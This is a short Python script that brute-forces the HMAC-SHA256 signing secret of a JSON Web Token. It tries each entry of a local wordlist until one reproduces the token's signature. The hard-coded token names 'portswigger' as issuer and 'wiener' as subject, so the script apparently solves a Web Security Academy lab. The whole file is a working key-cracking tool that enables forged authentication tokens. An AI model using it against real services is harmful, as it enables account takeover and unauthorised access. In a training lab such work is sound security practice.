import hmac, hashlib, base64

token = "eyJraWQiOiJmMjQwMTEwOC1iMmYyLTQxNzctYmFiNS0yZTc2ZDI0MmZmZDUiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJwb3J0c3dpZ2dlciIsImV4cCI6MTc5Nzc3MzUwOCwic3ViIjoid2llbmVyIn0.Chf8jVddNy8mdrGva2qRbOGIhOumd8VvSBEGbx0wzzc"

header_payload, signature = token.rsplit(".", 1)
sig_bytes = base64.urlsafe_b64decode(signature + "==")

found = False

with open("/home/cyber/Downloads/jwt.secrets.list", "r", encoding="latin-1") as f:
    for line in f:
        secret = line.strip()
        if not secret:
            continue
        calc = hmac.new(secret.encode(), header_payload.encode(), hashlib.sha256).digest()
        if calc == sig_bytes:
            print("[+] SECRET FOUND:", secret)
            found = True
            break

if not found:
    print("[-] Not found")
